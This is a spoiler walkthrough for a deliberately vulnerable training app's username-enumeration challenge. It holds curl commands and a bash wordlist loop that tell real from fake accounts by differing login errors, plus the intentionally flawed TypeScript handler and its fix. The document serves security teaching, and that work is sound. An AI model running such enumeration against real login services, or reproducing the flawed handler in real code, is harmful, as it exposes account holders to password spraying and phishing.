# Who's on the team sheet? (`user-enumeration-login`) — SPOILER

> [!WARNING]
> Spoiler: this is the full solution. Try the in-app hints first.

**Difficulty:** 1★ · **Category:** authentication · **OWASP:** A07:2025 · **CWE:** CWE-204 (Observable Response Discrepancy)

## Goal

Use the login form to find out which usernames belong to real managers, without knowing any password. The challenge is solved once the same client has confirmed **three different existing usernames** (via `WRONG_PASSWORD`) and has also seen **at least one** `USER_NOT_FOUND`, within about 15 minutes.

## Walkthrough

All requests use the API at `http://127.0.0.1:3000` (the full stack; use `:3001` for `npm run dev`).

1. Try to log in with a username you just made up:

   ```bash
   curl -s http://127.0.0.1:3000/api/auth/login \
     -H 'Content-Type: application/json' \
     -d '{"username":"zz_nobody","password":"x"}' | jq
   ```

   ```json
   { "error": { "code": "USER_NOT_FOUND", "message": "No manager with that username" } }
   ```

2. Now try a username you know exists, such as `admin`, with a wrong password:

   ```bash
   curl -s http://127.0.0.1:3000/api/auth/login \
     -H 'Content-Type: application/json' \
     -d '{"username":"admin","password":"x"}' | jq
   ```

   ```json
   { "error": { "code": "WRONG_PASSWORD", "message": "Wrong password" } }
   ```

   Both are `401`, but the code and message differ. That difference is a yes/no oracle: "does this account exist?"

3. Run a small wordlist through the oracle. Football-ish names, first-name-plus-initial-plus-year patterns and a few common handles are good guesses:

   ```bash
   for u in admin aishaf95 paula_cabrera22 jordand75 scout_robin coach_bob manager1 test; do
     code=$(curl -s http://127.0.0.1:3000/api/auth/login \
       -H 'Content-Type: application/json' \
       -d "{\"username\":\"$u\",\"password\":\"x\"}" | jq -r .error.code)
     echo "$u -> $code"
   done
   ```

   ```text
   admin -> WRONG_PASSWORD
   aishaf95 -> WRONG_PASSWORD
   paula_cabrera22 -> WRONG_PASSWORD
   jordand75 -> WRONG_PASSWORD
   scout_robin -> WRONG_PASSWORD
   coach_bob -> USER_NOT_FOUND
   manager1 -> USER_NOT_FOUND
   test -> USER_NOT_FOUND
   ```

   Every `WRONG_PASSWORD` is a confirmed account. Once three of them and at least one `USER_NOT_FOUND` have come back to you, the challenge flips to solved. A real attacker would now aim a password-spraying or credential-stuffing attack at just the confirmed names.

Detection only counts responses per client IP over about 15 minutes. It never blocks or slows you down. A manager who mistypes their own password a couple of times, or misspells their username once, does not solve it.

## Why it works

The vulnerability is in `apps/api/src/routes/auth.ts`, in `POST /api/auth/login`:

```ts
const row = rows[0];
// VULN(user-enumeration-login): distinct errors for "no such user" and "wrong password" reveal which usernames exist (CWE-204 / A07:2025).
if (!row) {
  throw new HttpError(401, 'USER_NOT_FOUND', 'No manager with that username');
}
if (!verifyPassword(password, row.password_hash)) {
  throw new HttpError(401, 'WRONG_PASSWORD', 'Wrong password');
}
```

Splitting the two failure cases looks helpful: the user learns *what* they got wrong. But the login form is open to everyone, so it also tells an anonymous attacker whether any given username is registered. That turns a guess at *two* secrets (username and password) into two separate, much easier guesses, and it hands over a clean target list for password spraying, credential stuffing and phishing.

Note that registration in the same file gets this right: a taken username and a taken email both return the same generic `ACCOUNT_EXISTS` error. The two handlers were written with different ideas of what is safe to reveal.

There is no rate limiting on the login endpoint either, so the oracle can be queried as fast as you like.

## How to fix it

Return **one** generic error for every failed login, and make the two paths look the same in every way an attacker can observe:

```ts
const row = rows[0];
// Same status, code and message whether or not the account exists.
if (!row || !verifyPassword(password, row.password_hash)) {
  throw new HttpError(401, 'INVALID_CREDENTIALS', 'Wrong username or password');
}
```

General guidance:

- Use the same status code, error code, message, headers and response shape for "unknown user" and "wrong password". Check that the UI doesn't reintroduce the difference (for example, by only clearing the password field in one case).
- Watch the timing too. Here an unknown user skips the password-hash check, so it may answer slightly faster. With a slow hash (bcrypt, Argon2) this gap is large: verify against a dummy hash when the user doesn't exist.
- Rate-limit login attempts per IP and per username, and add progressive delays or CAPTCHA after repeated failures. This slows down both enumeration and password guessing.
- Apply the same rule to every place that touches accounts: login, registration, "forgot password" and "change email". Any of them can leak which accounts exist.

## References

- OWASP Top 10:2025 — A07 Authentication Failures: <https://owasp.org/Top10/2025/>
- CWE-204: Observable Response Discrepancy: <https://cwe.mitre.org/data/definitions/204.html>
- PortSwigger Web Security Academy — Username enumeration (vulnerabilities in password-based login): <https://portswigger.net/web-security/authentication/password-based>
- OWASP Authentication Cheat Sheet — Authentication and error messages: <https://cheatsheetseries.owasp.org/cheatsheets/Authentication_Cheat_Sheet.html#authentication-and-error-messages>
